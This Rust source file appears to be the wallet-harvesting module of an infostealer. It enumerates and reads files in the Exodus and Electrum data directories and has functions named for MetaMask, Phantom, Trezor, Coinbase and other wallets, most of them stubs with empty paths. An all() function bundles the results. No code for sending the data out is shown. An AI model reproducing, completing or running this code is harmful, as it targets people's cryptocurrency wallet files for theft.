// src/modules/wallets.rs
use serde_json::{json, Value};
use std::fs;

fn scan_paths(paths: &[&str]) -> Value {
    let mut out = vec![];
    for base in paths {
        if let Ok(rd) = fs::read_dir(base) {
            for e in rd.flatten() {
                let p = e.path();
                if let Ok(data) = fs::read(&p) {
                    out.push(json!({"path": p.to_string_lossy(), "size": data.len()}));
                }
            }
        }
    }
    json!({"files": out})
}

pub fn metamask() -> Value { scan_paths(&[""]) }
pub fn phantom() -> Value { scan_paths(&[""]) }
pub fn trust() -> Value { scan_paths(&[""]) }
pub fn coinbase() -> Value { scan_paths(&[""]) }
pub fn binance() -> Value { scan_paths(&[""]) }
pub fn exodus() -> Value {
    let base = dirs::data_dir().map(|p| p.join("Exodus"));
    match base {
        Some(p) if p.is_dir() => scan_paths(&[&p.to_string_lossy()]),
        _ => json!({"files": []}),
    }
}
pub fn electrum() -> Value {
    let base = dirs::data_dir().map(|p| p.join("Electrum"));
    match base {
        Some(p) if p.is_dir() => scan_paths(&[&p.to_string_lossy()]),
        _ => json!({"files": []}),
    }
}
pub fn atomic() -> Value { scan_paths(&[""]) }
pub fn coinomi() -> Value { scan_paths(&[""]) }
pub fn guarda() -> Value { scan_paths(&[""]) }
pub fn trezor() -> Value { scan_paths(&[""]) }
pub fn all() -> Value {
    json!({"metamask": metamask(), "phantom": phantom(), "exodus": exodus(), "electrum": electrum()})
}
